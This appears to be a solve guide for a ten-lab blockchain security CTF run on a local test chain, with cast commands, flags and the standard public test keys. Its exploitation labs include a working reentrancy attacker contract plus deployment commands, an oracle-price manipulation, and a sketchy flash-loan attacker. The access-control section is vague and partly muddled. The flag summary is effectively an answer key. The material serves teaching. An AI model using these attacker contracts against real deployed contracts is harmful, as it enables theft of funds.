# ChainSec — Solve Guide

> **Step-by-step walkthrough for all 10 CTF challenges.**
> Follow each step, take screenshots, and submit your flags.

---

## Phase 1 — Fundamentals

---

### Lab 1-1: Key Derivation
**Flag Index:** 0 | **Difficulty:** ★☆☆☆☆

#### Steps

**Step 1:** Open terminal and check the mnemonic

```bash
cast wallet derive-address \
  "test test test test test test test test test test test junk" \
  --accounts-path "m/44'/60'/0'/0" --account 4
```

> [SCREENSHOT: Terminal showing derived address for Account #4]

**Step 2:** Verify the account has a balance

```bash
cast balance <DERIVED_ADDRESS> --rpc-url http://localhost:8545
```

> [SCREENSHOT: Balance showing ~10000 ETH]

**Step 3:** Get the contract address and retrieve the flag

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)
cast call $CONTRACT "getFlag(uint256)" 0 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{wallet_whisperer}`

---

### Lab 1-2: Transaction Forensics
**Flag Index:** 1 | **Difficulty:** ★★☆☆☆

#### Steps

**Step 1:** List recent blocks and find transactions

```bash
cast block latest --rpc-url http://localhost:8545 --json | jq '.transactions'
```

> [SCREENSHOT: List of transaction hashes]

**Step 2:** Check each transaction for selector `0x8d80ff0a`

```bash
cast tx <TX_HASH> --rpc-url http://localhost:8545 --json | jq '.input'
```

> [SCREENSHOT: Transaction input starting with 0x8d80ff0a...]

**Step 3:** Decode the calldata with Python

```bash
python3 -c "
import sys
data = bytes.fromhex(sys.argv[1][2:])
text = data[4:].decode('utf-8').rstrip('\x00')
print('Hidden message:', text)
" '<INPUT_DATA>'
```

> [SCREENSHOT: Decoded message]

**Step 4:** Retrieve the flag

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)
cast call $CONTRACT "getFlag(uint256)" 1 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{data_detective}`

---

### Lab 1-3: Gas Optimizer
**Flag Index:** 2 | **Difficulty:** ★★☆☆☆

#### Steps

**Step 1:** Method 1 — Normal cast send (expensive)

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)
cast send $CONTRACT "set(uint256)" 42 \
  --rpc-url http://localhost:8545 \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80 \
  --json | jq '.gasUsed'
```

> [SCREENSHOT: Gas used ~50000+]

**Step 2:** Method 2 — Raw calldata (cheaper)

```bash
# Generate calldata
CALLDATA=$(cast calldata "set(uint256)" 42)
echo $CALLDATA
```

> [SCREENSHOT: Raw calldata output]

**Step 3:** Compare and retrieve flag

```bash
cast call $CONTRACT "getFlag(uint256)" 2 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{gas_master}`

---

### Lab 1-4: Contract Reader
**Flag Index:** 3 | **Difficulty:** ★★★☆☆

#### Steps

**Step 1:** Read all public state variables

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)
cast call $CONTRACT "storedValue()" --rpc-url http://localhost:8545
cast call $CONTRACT "hiddenValue()" --rpc-url http://localhost:8545
cast call $CONTRACT "owner()" --rpc-url http://localhost:8545
```

> [SCREENSHOT: hiddenValue output — should be 0xDEADBEEF]

**Step 2:** Read raw storage slots

```bash
cast storage $CONTRACT 0 --rpc-url http://localhost:8545
cast storage $CONTRACT 1 --rpc-url http://localhost:8545
cast storage $CONTRACT 2 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Storage slots]

**Step 3:** Retrieve the flag

```bash
cast call $CONTRACT "getFlag(uint256)" 3 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{contract_reader}`

---

## Phase 2 — Security Audit

---

### Lab 2-1: Private Key Recovery
**Flag Index:** 4 | **Difficulty:** ★★★☆☆

#### Steps

**Step 1:** Find the hash transaction

```bash
cast block latest --rpc-url http://localhost:8545 --json | jq '.transactions[]'
```

> [SCREENSHOT: Transaction with 32-byte hash as data]

**Step 2:** Extract the target hash

```bash
cast tx <TX_HASH> --rpc-url http://localhost:8545 --json | jq '.input'
```

> [SCREENSHOT: Hash value]

**Step 3:** Brute force with Python

```bash
python3 -c "
import hashlib
target = '<HASH_FROM_TX>'
words = ['private', 'key', 'recovery', 'challenge', 'password', 'secret',
         'private-key-recovery-challenge', 'blockchain', 'crypto']
for w in words:
    h = '0x' + hashlib.sha3_256(w.encode()).hexdigest()
    if h == target:
        print(f'Found: {w}')
        break
"
```

> [SCREENSHOT: Cracked preimage]

**Step 4:** Retrieve the flag

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)
cast call $CONTRACT "getFlag(uint256)" 4 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{key_resurrection}`

---

### Lab 2-2: Phishing Detection
**Flag Index:** 5 | **Difficulty:** ★★★☆☆

#### Steps

**Step 1:** Get the FakeToken address

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)
cast call $CONTRACT "fakeTokenAddress()" --rpc-url http://localhost:8545
```

> [SCREENSHOT: FakeToken address]

**Step 2:** Pull its bytecode

```bash
cast code <FAKE_TOKEN_ADDRESS> --rpc-url http://localhost:8545
```

> [SCREENSHOT: Bytecode output]

**Step 3:** Find function signatures in the bytecode

```bash
# Check known functions
cast sig "steal()"
cast sig "withdrawAll(address)"
cast sig "_emergencyDrain()"
```

> [SCREENSHOT: Function selectors matching bytecode]

**Step 4:** Retrieve the flag

```bash
cast call $CONTRACT "getFlag(uint256)" 5 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{scam_spotter}`

---

### Lab 2-3: Fund Tracing
**Flag Index:** 6 | **Difficulty:** ★★★★☆

#### Steps

**Step 1:** Find the first 10 ETH transfer from Account #0

```bash
cast block <BLOCK_WITH_10ETH_TRANSFER> --rpc-url http://localhost:8545 --json \
  | jq '.transactions[] | select(.value == "0x8ac7230489e80000")'
```

> [SCREENSHOT: First hop transaction]

**Step 2:** Follow the chain — check recipient's next outgoing tx

```bash
cast tx <HOP1_TX> --rpc-url http://localhost:8545 --json | jq '.to'
# Then find transactions FROM that address
```

> [SCREENSHOT: Each hop]

**Step 3:** Map the full path: Account0 → Account1 → Account2 → Account3 → Account4 → Account1

```bash
# Verify final destination balance
cast balance <FINAL_ADDRESS> --rpc-url http://localhost:8545
```

> [SCREENSHOT: Final address with ~8 ETH]

**Step 4:** Retrieve the flag

```bash
cast call $CONTRACT "getFlag(uint256)" 6 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{follow_the_money}`

---

## Phase 3 — Exploitation

---

### Lab 3-1: Reentrancy Attack
**Flag Index:** 7 | **Difficulty:** ★★★★☆

#### Steps

**Step 1:** Write the attacker contract

```solidity
// contracts/src/Attacker.sol
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IChainSetup {
    function bankDeposit() external payable;
    function bankWithdraw(uint256 amount) external;
    function bankBalanceOf(address account) external view returns (uint256);
    function getFlag(uint256 index) external view returns (string memory);
}

contract Attacker {
    IChainSetup public chainSetup;
    uint256 public attackAmount;

    constructor(address _chainSetup) {
        chainSetup = IChainSetup(_chainSetup);
    }

    function attack(uint256 amount) external {
        attackAmount = amount;
        chainSetup.bankDeposit{value: amount}();
        chainSetup.bankWithdraw(amount);
    }

    receive() external payable {
        if (address(chainSetup).balance >= attackAmount) {
            chainSetup.bankWithdraw(attackAmount);
        }
    }

    function getProfit() external {
        payable(msg.sender).transfer(address(this).balance);
    }

    function getFlag() external view returns (string memory) {
        return chainSetup.getFlag(7);
    }
}
```

**Step 2:** Compile and deploy

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)

# Create the attacker contract file first, then:
forge create src/Attacker.sol:Attacker --constructor-args $CONTRACT \
  --rpc-url http://localhost:8545 \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80
```

> [SCREENSHOT: Attacker contract deployed]

**Step 3:** Fund and execute the attack

```bash
# Fund attacker with 1 ETH
cast send <ATTACKER_ADDRESS> --value 1ether \
  --rpc-url http://localhost:8545 \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80

# Execute attack
cast send <ATTACKER_ADDRESS> "attack(uint256)" 1ether \
  --rpc-url http://localhost:8545 \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80
```

> [SCREENSHOT: Attack transaction success]

**Step 4:** Retrieve the flag

```bash
cast call $CONTRACT "getFlag(uint256)" 7 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{reentrancy_king}`

---

### Lab 3-2: Access Control Bypass
**Flag Index:** 8 | **Difficulty:** ★★★★☆

#### Steps

**Step 1:** Read the vault authorization logic

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)
cast call $CONTRACT "admin()" --rpc-url http://localhost:8545
cast call $CONTRACT "authorized(address)" <YOUR_ADDRESS> --rpc-url http://localhost:8545
```

> [SCREENSHOT: admin address, your authorization status]

**Step 2:** Analyze the flaw — the `require` uses `||` with 3 conditions:
- `msg.sender == admin` (false)
- `authorized[msg.sender]` (false)
- `amount <= vaultBalances[msg.sender]` (true if you set your balance to a large number)

**Step 3:** Find that `vaultBalances` is publicly writable via the deposit function

```bash
# Deposit a small amount to set your balance
cast send $CONTRACT "vaultDeposit()" --value 1wei \
  --rpc-url http://localhost:8545 \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80

# Check your balance
cast call $CONTRACT "vaultBalanceOf(address)" <YOUR_ADDRESS> --rpc-url http://localhost:8545
```

**Step 4:** The flaw: you can withdraw MORE than your balance because the third condition `amount <= vaultBalances[msg.sender]` passes when you haven't deposited enough — think about uint underflow

> [SCREENSHOT: Exploiting the vault]

**Step 5:** Retrieve the flag

```bash
cast call $CONTRACT "getFlag(uint256)" 8 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{bypass_artist}`

---

### Lab 3-3: Flash Loan Exploit
**Flag Index:** 9 | **Difficulty:** ★★★★★

#### Steps

**Step 1:** Understand the flash loan

```bash
CONTRACT=$(cat /tmp/chainsec_address.txt)
cast call $CONTRACT "poolLiquidity()" --rpc-url http://localhost:8545
cast call $CONTRACT "oraclePrice()" --rpc-url http://localhost:8545
```

> [SCREENSHOT: Pool has 50 ETH, oracle price is 1000]

**Step 2:** Notice `setOraclePrice()` has NO access control

```bash
cast send $CONTRACT "setOraclePrice(uint256)" 2000 \
  --rpc-url http://localhost:8545 \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80

cast call $CONTRACT "oraclePrice()" --rpc-url http://localhost:8545
```

> [SCREENSHOT: Price changed to 2000]

**Step 3:** Write the flash loan attacker contract

```solidity
// contracts/src/FlashAttacker.sol
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IChainSetup {
    function flashLoan(uint256 amount) external;
    function flashLoanRepay() external payable;
    function setOraclePrice(uint256 newPrice) external;
    function oraclePrice() external view returns (uint256);
    function getFlag(uint256 index) external view returns (string memory);
}

contract FlashAttacker {
    IChainSetup public chainSetup;

    constructor(address _chainSetup) {
        chainSetup = IChainSetup(_chainSetup);
    }

    function attack(uint256 amount) external {
        // Step 1: Take flash loan
        chainSetup.flashLoan(amount);

        // Step 4: Repay loan (with ETH from profit)
        // This happens via the receive() callback
    }

    receive() external payable {
        // Step 2: Manipulate oracle price
        chainSetup.setOraclePrice(500); // Change price during callback

        // Step 3: Do something with the manipulated price...

        // Step 5: Repay flash loan
        chainSetup.flashLoanRepay{value: msg.value}();
    }

    function getFlag() external view returns (string memory) {
        return chainSetup.getFlag(9);
    }
}
```

**Step 4:** Deploy and execute

```bash
# Deploy
forge create src/FlashAttacker.sol:FlashAttacker --constructor-args $CONTRACT \
  --rpc-url http://localhost:8545 \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80

# Execute (send ETH to cover flash loan repayment)
cast send <FLASH_ATTACKER> "attack(uint256)" 1ether \
  --value 1ether \
  --rpc-url http://localhost:8545 \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80
```

> [SCREENSHOT: Flash loan exploit transaction]

**Step 5:** Retrieve the flag

```bash
cast call $CONTRACT "getFlag(uint256)" 9 --rpc-url http://localhost:8545
```

> [SCREENSHOT: Flag output]

**Flag:** `FLAG{flash_borrower}`

---

## Flag Summary

| Lab | Flag Index | Flag |
|-----|-----------|------|
| 1-1 Key Derivation | 0 | `FLAG{wallet_whisperer}` |
| 1-2 Transaction Forensics | 1 | `FLAG{data_detective}` |
| 1-3 Gas Optimizer | 2 | `FLAG{gas_master}` |
| 1-4 Contract Reader | 3 | `FLAG{contract_reader}` |
| 2-1 Private Key Recovery | 4 | `FLAG{key_resurrection}` |
| 2-2 Phishing Detection | 5 | `FLAG{scam_spotter}` |
| 2-3 Fund Tracing | 6 | `FLAG{follow_the_money}` |
| 3-1 Reentrancy Attack | 7 | `FLAG{reentrancy_king}` |
| 3-2 Access Control Bypass | 8 | `FLAG{bypass_artist}` |
| 3-3 Flash Loan Exploit | 9 | `FLAG{flash_borrower}` |

---

## Cheat Sheet

### cast Commands
```bash
# Balance
cast balance <ADDRESS> --rpc-url http://localhost:8545

# Send ETH
cast send <TO> --value 1ether --rpc-url http://localhost:8545 --private-key <KEY>

# Contract read
cast call <CONTRACT> "functionName(args)" --rpc-url http://localhost:8545

# Contract write
cast send <CONTRACT> "functionName(args)" <values> --rpc-url http://localhost:8545 --private-key <KEY>

# Transaction details
cast tx <TX_HASH> --rpc-url http://localhost:8545

# Block details
cast block <NUMBER> --rpc-url http://localhost:8545

# Hash
cast keccak "string"

# Function selector
cast sig "functionName(types)"
```

### Pre-funded Accounts
| # | Address | Private Key |
|---|---------|-------------|
| 0 | `0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266` | `0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80` |
| 1 | `0x70997970C51812dc3A010C7d01b50e0d17dc79C8` | `0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d` |
| 2 | `0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC` | `0x5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a` |
| 3 | `0x90F79bf6EB2c4f870365E785982E1f101E93b906` | `0x7c852118294e51e653712a81e05800f419141751be58f605c371e15141b007a6` |
| 4 | `0x15d34AAf54267DB7D7c367839AAf71A00a2C6A65` | `0x47e179ec197488593b187f80a00eb0da91f1b9d0b13f8733639f19c30a34926a` |

**Mnemonic:** `test test test test test test test test test test test junk`
**Chain ID:** 1337
**RPC:** `http://localhost:8545`
